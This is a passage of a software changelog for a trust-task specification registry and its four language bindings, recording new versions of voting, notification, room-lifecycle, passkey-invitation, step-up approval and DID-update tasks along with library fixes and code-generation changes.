  notificationId, with revision for change and withdrawal; the receipt is
  the same whatever the recipient did.

  notifications/relay/0.1 lets the addressee pass it on, carrying the
  received document whole and opaque so every signed member survives; the
  recipient verifies every layer, to at most four relays.

  vta/notifications/list, show and dismiss (0.1) are the principal's view
  of what its VTA holds, per context; show returns the delivering document
  as received.

  Implements VTI-NTF-001 – VTI-NTF-063 (trustoverip/dtgwg-vti-spec#91).

- **voting**: A member-party election's ticket claim says nothing to an unproven claimant, and a presentation outage is indeterminate whatever the election (vtc/elections/tickets/issue/0.3, vtc/elections/show/0.6, vta/pcs/voter/register/0.5, vta/pcs/voter/read/0.6) (#1011)

Follows trustoverip/dtgwg-vti-spec#90 (VTI-VOT-015 - VTI-VOT-018,
  VTI-VOT-025).

- **voting**: An election put to a member party's members is shown only to a reader who proves that membership (vtc/elections/show/0.5, vtc/elections/list/0.5, vta/pcs/voter/read/0.5) (#1010)

Follows trustoverip/dtgwg-vti-spec VTI-VOT-015/016. Under show/0.4 and
  list/0.4, an election whose credential roll names a member party was shown
  to any caller, so its title, questions and options were public.

  - vtc/elections/show/0.5 (extends 0.4): optional `presentation` in the form
    tickets/issue/0.2 carries (nonce = document id, domain/aud = community,
    in a document the holder signs). Considered only for a member-party
    election the caller cannot otherwise see, in a signed document within the
    acceptance window and used once; checked as tickets/issue/0.2 item 5.2 to
    5.4. Every failure, indeterminate included, is electionUnknown. Never a
    refusal for carrying one. maxDocumentBytes.request 98304.
  - vtc/elections/list/0.5 (extends 0.4): prose only. A member-party
    election is listed only to administrators and the party itself; to
    everyone else it is omitted, with no stub. A list never carries a
    presentation.
  - vta/pcs/voter/read/0.5: signs list/0.5 and show/0.5; optional
    `membershipCredential` (only with read = show, a dependentSchemas rule),
    which the engine presents from the vault in the show it signs. New code
    membershipCredentialUnusable.
  - CONVENTIONS.md: a Member-party election term, and the §4 row for
    list/show.

- **voting**: A credential roll, proven when the ticket is claimed (voting/_shared/0.4, vtc/elections/tickets/issue/0.2) (#1008)

* feat(voting): a credential roll, proven when the ticket is claimed (voting/_shared/0.4, vtc/elections/tickets/issue/0.2)

  Follows trustoverip/dtgwg-vti-spec#88 (VTI-VOT-021, VTI-VOT-022,
  VTI-VOT-025 – VTI-VOT-028, VTI-VOT-090).

  voting/_shared/0.4 appends `credential` to the roll rule, with `roll.memberOf`
  naming exactly one DID: the community, one of its groups, or a community or
  network it recognises. memberOf is required with `credential` and refused with
  every other rule, and `listed` is refused with `credential` (dependentSchemas,
  which the generators read as an optional member). Disclosure gains an optional
  RollCredentialDisclosure saying whose credential counts (VTI-VOT-090).

  Every task carrying the manifest takes a new version re-pinned to 0.4, and the
  signed reads name the newer reads. vtc/elections/tickets/issue/0.2 (extends 0.1)
  carries the membership presentation, bound to the document's id and the
  community, checked at issuance, with five appended error codes.
  vtc/elections/create/0.5 refuses an untrusted memberOf (rollUntrusted,
  rollIndeterminate). vta/pcs/voter/register/0.4 presents a vault credential in
  the ticket document it signs. vtc/elections/list/0.4 (extends 0.3) says who sees
  an election under a credential roll.

## 0.28.8 — 2026-11-02


### Added

- **vtc/rooms/community**: Archive, unarchive, remove and removal/cancel 0.1; get/list 0.4, members/add+list 0.2, memberships/list 0.2 (#1006)

A community could create a room it owns and change its members, but never
  close or end one. This adds an owner's lifecycle for a community-owned room,
  distinct from the host's computed clock (live/lapsed/dormant/reclaimable):

  - active
  - archived, with an access: readOnly (members keep reading; the host refuses
    every write, upload and curation) or noAccess (the community's VTA resets
    the room — one `room` withdrawal — and re-issues the community's own
    credentials; each admitted member becomes `suspended`). Open offers are
    withdrawn either way. Reversible: vtc/rooms/community/unarchive restores
    suspended members in the background by re-issuing their membership and
    authority, collected as an offers/list renewal.
  - removalScheduled: only from archived (removal is the second of two
    deliberate acts). The room is noAccess and its content kept until purgeAt,
    after a grace period (graceDays, or the community's configured default;
    30 days in the reference implementation). vtc/rooms/community/removal/cancel
    returns it to archived/noAccess.
  - purging: graceDays 0, or the grace period ended. Deletes every record,
    epoch link, commit, revocation list, file in every storage config, transfer
    and the host record; drops kept credentials and owed removals; unbinds
    groups; stops serving a serverless DID log; SHOULD have the VTA delete the
    room's DID (a refusal there does not hold the purge). Retried with backoff,
    progress in status.purge, never reversible.
  - removed: a tombstone with the host record as it last stood.

  A change part-way through at the VTA (a reset the host accepted before the
  community's own credentials were re-issued) is reported as
  status.pendingChange and finished by the community.

  New shared definitions in vtc/_shared/0.5 (RoomState, ArchiveAccess,
  RoomStatus, PendingChange, PurgeProgress, CommunityRoomV3, MemberStateV2,
  RoomMemberV2, RoomMembershipV2). get/list 0.4 carry status (list gains a
  `states` filter; removed rooms only when asked for); members/add 0.2 refuses
  a room that is not active (wrongState); members/list 0.2 and
  memberships/list 0.2 add `suspended`, and memberships/list the room's own
  state so member surfaces can say read-only, closed or going away.
  rooms/keys/act 0.10 adds vtc/rooms/memberships/list/0.2 to its table so a
  member's key holder can sign it.

  Rust, TS, Go and Dart bindings regenerated.

## 0.28.7 — 2026-11-01


### Added

- **voting**: TextReleaseThreshold may be as low as 1, disclosed below 10 (voting/_shared/0.3) (#1002)

* spec(voting): textReleaseThreshold may be as low as 1, disclosed below 10 (voting/_shared/0.3)

  VTI-VOT-065 now lets an election release text answers from a threshold of
  1: it MUST be at least 1 and SHOULD be at least 10, and below 10 the
  disclosure a member is shown before requesting a ticket MUST say so and
  that a written answer may identify its author (VTI-VOT-090). Small
  communities and surveys need written answers; the risk is disclosed rather
  than forbidden.

  voting/_shared/0.3 is 0.2 with Manifest.textReleaseThreshold minimum 1.
  Every task whose schema carries the Manifest gets a new version pinned to
  it: voting/election/register/0.3, voting/election/show/0.3,
  vta/pcs/trustee/{deal/0.4, enrol/0.3, justify/0.4, keys/0.4},
  vta/pcs/vote/0.3, vta/pcs/vote-encrypted/0.4, vta/pcs/voter/register/0.3,
  vtc/elections/create/0.4 and vtc/elections/show/0.3. The two signed reads
  that name a show version on the wire move with it: vta/pcs/trustee/read/0.3
  and vta/pcs/voter/read/0.3. Prose references in current specs follow.

## 0.28.6 — 2026-11-01


### Build & CI

- **ts**: An object type that only gains optional members is API-compatible (#995)

## 0.28.5 — 2026-11-01


### Added

- **vtc/elections/ballot-boxes/list**: 0.1 reads the community's trusted ballot boxes (#998)

A manifest must name one of the community's trusted voting services in
  ballotBox (VTI-VOT-082), or vtc/elections/create refuses it with
  ballotBoxNotTrusted, but nothing let an administrator read that list: they
  had to ask whoever operates the community's host. VTI's console manifest
  builder could offer only a free-text DID field.

  vtc/elections/ballot-boxes/list/0.1 answers a holder of
  vtc.elections.manage with every trusted ballot box: its DID exactly as
  ballotBox must name it, and the operator and sameOperator members are shown
  for an election naming it (VTI-VOT-090), so the administrator choosing one
  sees what their members will. Read-only; the list stays host configuration,
  changed by no task.

  Rust, TS, Go and Dart bindings regenerated.

## 0.28.4 — 2026-10-30


### Added

- **vta/webvh/dids/update**: 1.1 lists or removes an existing log's did:scid alias (#992)

* feat(vta/webvh/dids/update): 1.1 lists or removes an existing log's did:scid alias

  Every did:webvh log is also a did:scid:vh:1 identity, but the two are distinct
  subjects until the did:webvh document lists the did:scid DID URL in
  alsoKnownAs (VTI-KEY-164). create/1.2 lists it in the first entry by default;
  a log created before it, or without it, had no way to get it but sending a
  whole replacement document with a hand-built DID URL — and the src encoding
  (`%3A` for a port, `/` for each `:`) is exactly what a client gets wrong.

  1.1 adds `scidAlsoKnownAs` (boolean): true lists the DID URL for the log's
  current location (replacing one left from before a move), false removes
  every did:scid entry naming this SCID. The agent derives the DID URL; the
  caller never writes it. The response reports `scidAlsoKnownAs` and
  `scidDidUrl`. New codes: `scidAliasRequired` (removing the alias of an
  identity the agent presents as did:scid, VTI-KEY-166) and `noChange` (an
  entry identical to the latest is not published, so the update key is not
  rotated for nothing).

  This is the pre-key-role path: vta/dids/update refuses every identity created
  before key roles (notKeyRoleIdentity), which is every did:webvh DID that
  exists today. Only adds, so 1.1 extends 1.0. All four bindings regenerated.

- **peer-check**: Peer-check/ask 0.1 — a signed yes or no from a peer's own device (#973)

* feat(peer-check): peer-check/ask 0.1 — a signed yes or no from a peer's own device

  One party asks another a short question, such as "did you just ask me
  for this?", over a channel they already share. The responder's device
  prompts its user and returns a signed answer that echoes the challenge
  and carries the task digest of the request, so the asker can verify it
  against the responder's DID and it cannot be replayed against another
  ask.

  Draft. Specification, schema, negative examples and the regenerated Rust,
  TypeScript, Go and Dart bindings.

- **rooms/keys/act**: 0.9 completes rooms/records/put/0.4 (#990)

rooms/records/put/0.4 (#987) lets a record on an open room carry a file,
  its description and random file key in cleartext.file. 0.8's table is
  closed (Recipient item 1) and names records/put at 0.1–0.3 only, so a
  conforming key holder refuses 0.4 with typeNotActable: a member whose keys
  their key holder holds could upload an open room's blob (upload/begin/0.2
  is in the table) but never write the record that names it, and the blob
  would sit unreferenced until collected.

  0.9 adds rooms/records/put/0.4 to the put row, write, presentation
  inserted, completed exactly as 0.3. The key holder neither mints nor checks
  the file key: the producer mints it (put 0.4 Producer item 7), the host
  checks the record (Host item 12), and the key holder signs what it was
  handed unaltered (Recipient item 6).

  Schemas are 0.8's and no error code is added; the table only widens, so
  0.9 declares extends: "0.8" and every spec naming 0.8 stays current. All
  four bindings regenerated.

## 0.28.3 — 2026-10-30


### Added

- **rooms/records/put**: 0.4 lets an open room's record carry a file (#987)

An open room could hold notes and nothing else. A file's description
  (FileManifest) could only travel inside a sealed record body, and its key could
  only be derived from the room's per-epoch storage key, and an open room has
  neither: no sealed body, and no group to derive a key from. rooms/blobs/* never
  cared about the tier; the gap was entirely on the record side.

  - rooms/records/put/0.4 (extends 0.3): cleartext gains an optional `file`, a
    FileManifest, and `blobs` may name that file's blob. On an open room the
    host, which can read the record, refuses with malformedRequest a record whose
    `blobs` is not exactly `cleartext.file.blobRef`, names a blob without a
    `file`, or whose `file` carries no `fileKey`.
  - rooms/_shared/0.1 FileManifest gains an optional `fileKey` (additive): on an
    open room the uploader mints the file key at random for that one file and
    carries it there; it MUST be absent from a sealed body, where the key is
    derived. Padding, STREAM, associated data and reading are unchanged, so
    there is one blob format and one reader for every tier. The key in the clear
    withholds nothing from the host, which the open tier never did, but keeps
    the stored blob opaque to a party holding only the storage.
  - The descriptions of `name` and `digest` now say what holds on each tier.

  All four bindings regenerated.

- **vtc/admin/invites**: Create and list 0.2 — passkey invitations, with did optional (#989)

* feat(vtc/admin/invites): create and list 0.2 — passkey invitations, with did optional

  vtc/admin/invites/create 0.1 required `did`, so an administrator could invite
  only someone who already held a DID in a wallet; a passkey invitation — whose
  administrator DID is derived from the passkey registered at
  vtc/install/claim/passkey/finish 0.1 — could be issued only by the operator on
  the host.

  create 0.2:
  - `did` is optional. Present: a wallet invitation (claimed with
    vtc/install/claim/{start,finish} 0.3). Absent: a passkey invitation.
  - `did`, when present, must begin `did:`.
  - Both kinds confer the same authority: an administrator entry with the
    community's full administrative authority, delegated by the inviter,
    labelled with `label`. A wallet invitation writes it now for a DID with no
    entry; a passkey invitation records it with the invitation and
    passkey/finish item 9 writes it for the derived DID.
  - A passkey invitation costs what an entry-writing wallet invitation costs
    (the inviter's step-up, another administrator's consent): at its claim no
    administrator is present to authorise it, so issuing it is the grant.
  - The response gains a required `kind` (`wallet` | `passkey`);
    `aclEntryCreated` is always false for a passkey invitation.

  list 0.2 (with vtc/_shared/0.2/invite): each InviteSummary gains a required
  `kind`; a passkey invitation's `targetDid` is absent until it is consumed, then
  the derived DID.

  revoke is unchanged (it takes only `jti`); its prose now links the 0.2
  versions.

- **vta/dids**: Method-neutral key-role family, creation and recovery, with per-method profiles (#986)

* feat(vta/dids): method-neutral key-role family, creation and recovery, with per-method profiles



### Specifications

- **vtc/install/claim/finish**: An invitation binds the approver at finish, not at bootstrap (#988)

vtc/install/claim/finish/0.3 item 6 made the founder's approver binding wait
  for vtc/admin/bootstrap. On an invitation of an additional administrator —
  a token naming a DID whose administrator entry the invitation already wrote —
  bootstrap answers alreadyBootstrapped, so the binding never took effect and
  the invited administrator could answer no step-up.

  New item 7: when the community already has an administrator, the binding
  takes effect at finish, with the claim, as vtc/install/claim/passkey/finish
  0.1 item 9 already writes an invited administrator's entry at finish. The
  fresh-community rule (bind at bootstrap, discard if the token lapses) is
  unchanged. Prose only; no schema change.

## 0.28.2 — 2026-10-29


### Added

- **auth/step-up/approve-response**: 0.7 — the approver's own passkey assertion is evidence on its own (#983)

0.5 and 0.6 required the approver's framework proof on every answer, and 0.6
  counted a console key's proof as the administrator's it acts for, while
  auth/signing-key/enroll/0.2 item 7 forbids a delegated key's proof on any
  approve-response. A console administrator therefore had no conforming answer:
  the console holds only a delegated key.

  0.7 resolves the contradiction in enroll's favour:
  - a delegated key's proof never counts as the approver's, for any gate
    (subjectMismatch);
  - approval evidence is the approver's own: a proof by its own DID
    (didSigned, approverSigned, every denial), or a user-verified WebAuthn
    assertion by a passkey the relying party registered to the approver, over
    the step-up challenge it bound to this approval — with no proof required;
  - an answer with no proof decides only what the assertion and the relying
    party's own state determine (decision approved, subject, session, bound
    operation, acr from the assertion; grantedAcr and ext ignored), and the
    pending step-up is taken atomically, since an unproved document's id is the
    sender's to choose;
  - proofRequirement is RECOMMENDED, conditional per gate;
  - assertionInvalid reasons are lowerCamelCase, adding userNotVerified and
    credentialNotAccepted.

  auth/signing-key/enroll/0.2's reference design (step 2) now answers with 0.7,
  unsigned, naming identityDid as issuer. Prose references to 0.6 elsewhere move
  to 0.7 (npm run fix-stale-references); approve-request/0.5 no longer says the
  answer is always signed.

- **vtc/members/role/set**: A community role moves with its own task (#982)

vtc/members/role/set/0.1 moves a subject's community role — member,
  moderator, issuer, admin, or a custom role — with a compare-and-swap on
  fromRole. Until now the community role moved with acl/change-role/0.1, which
  0.2 superseded with a purely administrative-role move; the community role,
  its role credential and the community's role-change policy are the VTC's
  notions, not the access-control list's, so they get a VTC task and
  acl/change-role stays the generic operation.

  What the move carries:
  - the administrative authority the community role implies, when the entry's
    authority is exactly the one its current role implies; authority stated on
    its own (acl/grant or acl/update 0.2) is kept and only the role moves;
  - a role credential (role VAC) re-issued at the new role for a subject with a
    member record, returned as roleVac and delivered best-effort.

- **vtc/install/claim/passkey**: Passkey install ceremony under its own slug (#976)

* feat(vtc/install/claim/passkey): passkey install ceremony under its own slug

  vtc/install/claim/{start,finish} 0.3 is a different ceremony from 0.2: the
  founder claims under a DID they already control, with a step-up approver.
  Because 0.3 is a later version of the same slug, it superseded 0.2, and the
  passkey install was scheduled for withdrawal with it, although 0.3 itself
  says "a passkey install keeps using 0.2".

  The two cannot share a 0.4: finish 0.3 declares `proof` REQUIRED (the
  founder's signature as their DID is the proof of control, enforced from the
  front matter by every consumer), and the passkey ceremony cannot carry one
  (the installer holds no key until the passkey exists). One version serving
  both would leave the wallet ceremony's proof requirement to prose.

  So the passkey ceremony moves, wire-unchanged, to
  vtc/install/claim/passkey/{start,finish}/0.1, and each ceremony versions on
  its own:

  - Payloads are 0.2's; framework Ext re-pinned to 0.4; Security & Privacy,
    Authorization, Request/Response examples written to current conventions.
  - passkey/finish declares the response `proof` REQUIRED and
    `discloses: secret`: it carries the bearer setup-session token (as
    finish 0.3's does). 0.2 declared neither.
  - vtc/install/claim/{start,finish} 0.2 are retired with `supersededBy`
    naming the passkey slug, so their deprecation note points at the right
    successor rather than at the wallet ceremony.
  - start 0.3's `tokenNamesNoDid` and the 0.3 change notes point at the new
    slug instead of 0.2.

  Also fixes persona/contact/put 1.2's Status paragraph, which still carried
  1.1's "Version 1.0 remains in force; 1.1 is a backwards-compatible MINOR
  increment".

- **rooms/owner/group/remove**: 0.4 — remove a private room's member from the group (#975)

0.2 and 0.3 refused a `private` room with `privateRoom` and sent the owner
  to 0.1, which the spec called the way to remove a member of a private room.
  0.1 is superseded all the same, so once it is withdrawn no task could take
  a private-room member out of the MLS group.

  0.4 takes that tier in. On an `attributed` room it is 0.3: withdraw the
  member's credentials at the host first, then advance. On a `private` room
  it removes the leaf and advances the room, builds no revocation list (the
  host cannot be told whom to refuse), and answers `withdrawn: false`.

  - `privateRoom` is no longer declared.
  - `signingKeyId` is optional; still required (as `noSigningKey`) on any
    room that is not private.
  - The response gains a required `withdrawn` boolean; `revocation` is
    present only when it is true.
  - Item 8 (settling a pending removal) is 0.3's, with a pending removal that
    carries no list settled by its step 3 alone.
  - A producer MUST NOT report `withdrawn: false` as a withdrawal.

  Prose links to remove/0.3 in neighbouring rooms specs move to 0.4
  (fix-stale-references). vtc/rooms/community/members/remove 0.2 and
  rooms/owner/revoke 0.1 are clarified in place to allow 0.4 for a private
  room alongside 0.1.



### Fixed

- Stamp issuedAt in whole seconds in every library (#970) (#979)

Rust wrote `issuedAt` with `Utc::now()`, which chrono serializes at the
  clock's precision: nine fractional digits on Linux, on every error response
  `dispatch_or_reject` / `reject_with` built and every response `respond_with`
  built. TypeScript wrote milliseconds with `toISOString()`. SPEC §13.1 item 3
  calls a full-precision timestamp a fingerprint and lets a producer round
  `issuedAt` down; readers with a narrower RFC 3339 profile refused these
  documents.

  Every instant the framework stamps is now UTC in whole seconds, rounded
  down, the form Go (`SystemClock`) and Dart (`systemClock`) already wrote:

  - trust-tasks-rs: new `issued_at_now()`, used by `reject_with_recipient`,
    `respond_with` and the dispatchers' error responses.
  - trust-tasks-https: the client's default `issuedAt` and the server's two
    fallback error documents.
  - trust-tasks-capability-client: built documents and `new_attempt`.
  - @openvtc/trust-tasks: new `issuedAtNow()`, the default clock of
    `rejectWithRecipient` / `rejectWith` / `respondWith`.
  - @openvtc/trust-tasks-capability-client: built documents and `newAttempt`.

  A whole second is inside every acceptance window a consumer applies, so no
  specification has to opt in; the minute or hour §13.1 permits is left to a
  specification that states its skew. Rounding down never future-dates a
  document (§7.2 item 13). Readers are unchanged and keep accepting any RFC
  3339 precision and offset; received documents are never re-stamped, so
  proofs and item-11 digests are unaffected.

  The same vectors are pinned in all four libraries (tests/issued_at_precision.rs,
  test/issued-at.test.ts, trusttasks/issued_at_test.go,
  test/issued_at_test.dart): what is written, and that 0, 1, 3, 6 and 9
  fractional digits and an offset are all read.



### Specifications

- **vta/contexts/delete**: 1.1 bounds its acceptance of 1.0 by 1.0's withdrawal (#981)

"A 1.1 consumer MUST still accept 1.0" read as a perpetual obligation. It
  only restated SPEC §5.2, which requires an implementation at M.N to accept
  every earlier MINOR, and §5.3.3 ends that obligation when the earlier version
  is withdrawn. 1.1 now says so: until 1.0 is withdrawn a 1.1 consumer accepts it
  and answers it as 1.0 specifies; afterwards it MAY refuse it with
  unsupportedVersion, and a producer MUST NOT send it.

  An in-place prose edit: 1.1 is a draft, and the change touches neither its
  schema nor its front matter (SPEC §5.2, editorial changes to a draft).

- **vtc/install/claim/passkey**: Prove possession of the passkey before any authority (#978)

A WebAuthn registration under the `none` attestation format, which most
  platform passkeys use, signs nothing: it names the key the administrator's
  DID is derived from but does not prove the installer holds it. The passkey
  install now proves possession before a setup-session token is minted or any
  administrator entry is written, whatever the attestation format.

  - start's response adds `assertionOptions` (required): request options with
    a second fresh challenge (>=128 bits, distinct from the creation
    challenge, single-use, bound to the registration), no allowCredentials.
  - finish's request adds `webauthnAssertion` (required): one
    navigator.credentials.get() assertion by the just-registered credential
    over that challenge. finish verifies it as WebAuthn §7.2 does, against
    the registered key (EdDSA/Ed25519 or ES256/P-256), before consuming the
    token, minting the setup-session token or writing an entry. Refusal:
    new declared code `possessionUnproven`, nothing consumed.
  - For an invitation of an additional administrator (the community already
    has one, so vtc/admin/bootstrap answers alreadyBootstrapped), finish
    writes the entry for the derived DID, after the assertion. On a fresh
    community bootstrap writes it from the setup-session token, as before.
  - Security & Privacy: possession is proven before any authority is granted.

  Tightened in place: both versions are `draft` and unreleased (merged in
  #976, held in Release PR #977), so SPEC §5.2's draft allowance applies and
  check-published-schemas has no released copy to compare against.
  vtc/admin/bootstrap/0.1 is unchanged and keeps working for its other caller,
  vtc/install/claim/finish 0.3: the assertion rides in finish, not bootstrap,
  because bootstrap never runs for an invited administrator.

  VTI note: `vtc admin invite` will have two kinds — `--did X` uses the 0.3
  wallet ceremony (token names X); no `--did` is a passkey invite, whose ACL
  entry is written from the derived DID at finish (or at bootstrap on a fresh
  community).

## 0.28.1 — 2026-10-28


### Added

- **vta/contexts/delete**: 1.1 — settle host copies first; abandonHostCopies (#967)

1.0 removed every local record and reported a host copy it could not
  remove in daemonCleanupErrors after the fact, so the caller learned that
  DIDs were still resolving only once the records — and the keys that
  could remove them — were gone. A DID whose hosting server was no longer
  registered refused the whole deletion, with no way to complete it through
  this task: a context whose host had gone for good could not be deleted.

  1.1 settles every host copy before anything local is removed. A copy
  that cannot be confirmed removed (host down, refusing, unanswered, or no
  longer known to the VTA) refuses with the new
  vta/contexts/delete:hostCleanupFailed — retryable, details pinned by a
  detailsSchema listing each DID, its server and why — and nothing local
  is deleted. A producer shows those DIDs to a human and asks whether to
  wait for the host or retry with the new abandonHostCopies, which
  completes the deletion and reports the abandoned copies in
  daemonCleanupErrors. A host answering that it no longer holds the log has
  removed it, so a retry after a partial settle completes. The consumer
  SHOULD bound the time spent on hosts, in total, to answer within the
  requester's timeout.

  abandonHostCopies is an explicitness flag like force, not a privilege,
  and a producer MUST NOT set it on a first attempt without being told to.
  A 1.1 consumer still accepts 1.0 and answers it as 1.0 specifies.

  Regenerated the Rust, TypeScript, Go and Dart bindings; 1.0 is now
  marked superseded. The stale-reference fixer moved create/1.0 and
  preview-delete/1.0's links to 1.1.

## 0.28.0 — 2026-10-27


### Added

- **ts, go**: Trust-task-error/0.6 and the unsupportedExtension and indeterminate standard codes (#961)

* feat(ts)!: trust-task-error/0.6 and the unsupportedExtension and indeterminate standard codes

  Framework 0.7.0 added unsupportedExtension to the standard codes, and the
  indeterminate ruling (SPEC §8.3) adds indeterminate: the recipient could
  not decide because something it needed and does not control could not
  be obtained or checked, which is neither a refusal nor a failed
  verification. Both live in the closed code list of the trust-task-error
  payload schema, so they need a new version.

  - specs/trust-task-error/0.6: both codes appended to the enum, and
    extends: "0.5", which the build checks. References to 0.5 across the
    registry therefore stay current, and no other spec changes.
  - All four libraries recognize both codes and emit 0.6:
    trust_task_error_type_uri(), TRUST_TASK_ERROR_TYPE_URI,
    TrustTaskErrorTypeURI and trustTaskErrorTypeUri move together.
    Rust's StandardCode is hand-written (trust-task-error is in
    SKIP_SLUGS) and gains UnsupportedExtension and Indeterminate, with
    indeterminate retryable by default as §8.3 gives it.
  - The HTTPS binding's status table maps unsupportedExtension to 422 and
    indeterminate to 503, in the binding prose, trust-tasks-https and
    trust_tasks_https. The Dart package spells the new codes out so it
    still builds against a core that predates them.

  Breaking for @openvtc/trust-tasks only: StandardCode is a closed union
  there, so an exhaustive switch over it stops compiling. Rust's
  StandardCode is #[non_exhaustive] and Go's and Dart's are open string
  types, so the change is additive for them.

  Part of trustoverip/dtgwg-trust-tasks-spec#42.

- **registry**: Declare carried protocols in front matter (#959)

SPEC §9.4 Carried Protocols and §7.3 item 23 add a carries front-matter
  object naming the external protocol, version, defining reference and
  operation a specification carries.

  - spec.meta.schema.json accepts carries (all four members required).
  - The build records it in registry.json and checks §9.4 rule 1 across
    the tree: a slug carries one operation in every live version, and no
    two slugs carry the same operation of the same protocol version.
  - The spec page shows a Carries row linking the protocol.
  - registry/authorization/0.2 and registry/recognition/0.2 declare that
    they carry TRQP 2.0's authorization and recognition operations; their
    TRQP field-name sections now say so and name the party mapping.
  - CONTRIBUTING-SPECS gains "Carrying another protocol".
  - SPEC.md is regenerated from canonical main (bdf2cdd), which this
    needs for the §9.4 anchor.

  Part of trustoverip/dtgwg-trust-tasks-spec#43.



### Specifications

- **policy**: A consent decision carries its quorum and self-approval rule (#960)

policy/_shared/0.3 gave requireConsent.minApprovals a default of 1 and
  requireConsent.excludeRequester a default of false. JSON Schema defaults
  are annotations, but generators apply them, so a decision that omitted
  either sent a quorum of one, or let the requester approve itself, with
  nothing on the wire to show that nobody had chosen it. SPEC §6.6 rule 5
  now forbids a governance default in a shared schema component.

  - policy/_shared/0.4: both members required, defaults removed.
    task-consent/request/0.1 already requires both, so the policy decision
    and the consent request now agree.
  - policy/evaluate/0.4: policy/evaluate/0.3 re-pinned to the new
    component, which is its only change; the Security & Privacy section
    gains the four sub-headings a new version must carry.
  - policy/get/0.1 and policy/active/0.1 stay on 0.3: they use only
    PolicyModule, which is unchanged.
  - Stale references in task-consent prose moved to policy/evaluate/0.4.
  - Rust, TypeScript, Go and Dart regenerated. 0.1 to 0.3 of
    policy/evaluate are now marked superseded by 0.4.

  Part of trustoverip/dtgwg-trust-tasks-spec#39.

## 0.27.9 — 2026-10-27


### Added

- The prebuilt specification modules are deprecated in all four libraries; generate the tasks you use (#954)

Milestone 5 of docs/design/consumer-side-generation.md. Every prebuilt module
  outside the framework's own specifications (trust-task-*, trust-ceremony-*,
  _framework/) is deprecated, so that an application is told to pin the tasks it
  uses with the trust-tasks CLI and generate them instead. Nothing is removed:
  the withdrawal batch that removes them is chosen later, at least 90 days after
  this ships.

  Each library marks the prebuilt entry point where its toolchain reports a
  deprecation, never the module body, which is also what the consumer-side
  generators emit:

  - Rust: #[deprecated] on each gated family module in trust-tasks-rs's
    specs/mod.rs (trust-tasks-codegen). It reaches every path and item under the
    module; framework modules and trust-tasks-build's output are unmarked.
  - TypeScript: the root index re-exports each module as
    `import * as _X …; /** @deprecated … */ export import X = _X;`, because
    TypeScript ignores @deprecated on `export * as`. API compatibility against
    0.27.8: nothing removed or changed. A deep import of a module file is not
    marked; TypeScript has no module-level deprecation.
  - Go: a `Deprecated:` paragraph in each prebuilt package's doc, which gopls and
    staticcheck (SA1019) report on import.
  - Dart: @Deprecated on each prebuilt library's `library` directive, which the
    analyzer reports on import from another package. This package's own tests
    use them, so analysis_options ignores the same-package diagnostic SDKs
    before 3.4 report.

  The TS, Go and Dart equivalence tests mask exactly the mark; every consumer
  generator is still held to the prebuilt tree as before. Hand-written Rust that
  uses prebuilt modules on purpose — the acl-specimen test modules, the
  integration tests and the examples — carries #[allow(deprecated)]; none of the
  runtime does.

  GETTING-STARTED, the four library READMEs, the design doc and CLAUDE.md say
  so, and point at each language's generator.

- **ts**: Parse every SPEC §6.1 Type URI form in the runtime (#951)

The runtime hard-coded the public registry prefix, so extended error codes
  and `extends` routing failed for third-party (SPEC §6.5) specifications.
  A single parser (`parseTypeUri`, mirroring trust-tasks-rs `type_uri.rs`)
  now reads the registry form, the path form under any authority (https,
  DID URLs, ...) and the URN form, refusing http and malformed input.

  - `slugFromTypeUri`, `extendedCode` and `familyCode` accept every form and
    produce authority-free `<slug>:<local>` codes, as Rust does.
  - `extendsOf` / `extendsChain` / `readForSpec` walk a chain under the
    received Type URI's own authority and form, so a chain never crosses
    authorities and a third-party document never routes to a registry
    specification sharing its slug.
  - New exports: `parseTypeUri`, `tryParseTypeUri`, `formatTypeUri`,
    `typeUriWithVersion`, `sameSpecification`, `TypeUriError`,
    `FRAMEWORK_RESERVED_SLUGS`, `REGISTRY_TYPE_URI_AUTHORITY`, and the
    `TypeUri`, `TypeUriVariant`, `TypeUriErrorKind` types.



### Documentation

- An extended error code is read against the Type URI it answers, in SPEC.md and all four libraries (#953)

SPEC.md is regenerated from canonical main (trustoverip/dtgwg-trust-tasks-spec
  #35): an extended code carries a slug but no authority, so a party resolves
  it against the Type URI of the document the error reports on
  (inResponseTo.typeUri, else the request correlated by threadId) and never by
  its string alone; the namespace is always the slug's /-form, and the local
  code contains no colon. The regeneration also brings in #33 (declared
  `extends`, and `withdrawn` after a version is superseded), which the site
  already serves.

  Each library's extended-code docs say the same where a reader meets it:
  Rust's TrustTaskCode::Extended, TypeScript's extendedCode, Go's ExtendedCode
  and Dart's extendedCode.

## 0.27.8 — 2026-10-26


### Added

- **ts-gen**: An application generates only the TypeScript tasks it pins, byte-identical to the prebuilt modules (#940)

* feat(ts-gen, ts): an application generates only the TypeScript tasks it pins

  Milestone 3 (TypeScript) of consumer-side generation. New package
  @openvtc/trust-tasks-gen (trust-tasks-ts-gen/, bin trust-tasks-gen-ts): an
  independent port of scripts/build-ts-bindings.mjs whose input is
  trust-tasks.lock + the vendored bundles. Verifies every bundle's digest
  first, owns its --out directory (marker file, refuses a foreign one), skips
  withdrawn and framework specs with a note, and accepts third-party sources
  (trust-tasks/@<source>/..., generated under <out>/<source>/, a source-named
  namespace, identity from the bundle's typeUri).

  A bundle does not say which $defs came from a shared file, so the
  registry-wide hoisting into _shared/components.ts cannot be reproduced; each
  module declares its definitions once itself, under the names the prebuilt
  module exports them by.

  scripts/equivalence.mjs generates all 1,127 bundles and compares with
  trust-tasks-ts/src: every tail byte-identical, every schema JSON-equal with
  authored property order, 942 root declarations byte-identical (the other 185
  all have $defs of their own), 10,750 of 10,756 exported types identical under
  tsc and the remaining 6 mutually assignable.

  @openvtc/trust-tasks gains, additively, a `./runtime` export (the runtime
  without the prebuilt modules) and `declareExtends`, which generated code
  calls to register the locked versions' `extends` declarations.

  examples/consumer-app-ts pins the Rust example's three tasks plus one
  third-party fixture; it type-checks in 0.5 s / 0.2 GB against 1.8 s / 1.1 GB
  when importing the package root. CI: ts.yml gen-equivalence and
  consumer-app-ts. The package's first npm publish is manual, so it is not yet
  in TS_PACKAGES or the publish-npm matrix (RELEASING.md).

## 0.27.7 — 2026-10-26

## 0.27.6 — 2026-10-26


### Added

- **specs**: A version may declare it extends an earlier one, and every library reads the newer version as the older (#922)

* feat(specs): an extends declaration the build checks, and that keeps references along its chain current

- **codegen**: Superseded and retired spec versions are deprecated in every library, and withdrawn ones leave them in a quarterly batch (#921)

* feat(go): mark superseded and retired spec versions deprecated, and omit withdrawn ones

  Every generated request package now exports `const Deprecation` (empty for a
  current version, otherwise "superseded by <slug>/<M.N>", "retired; use
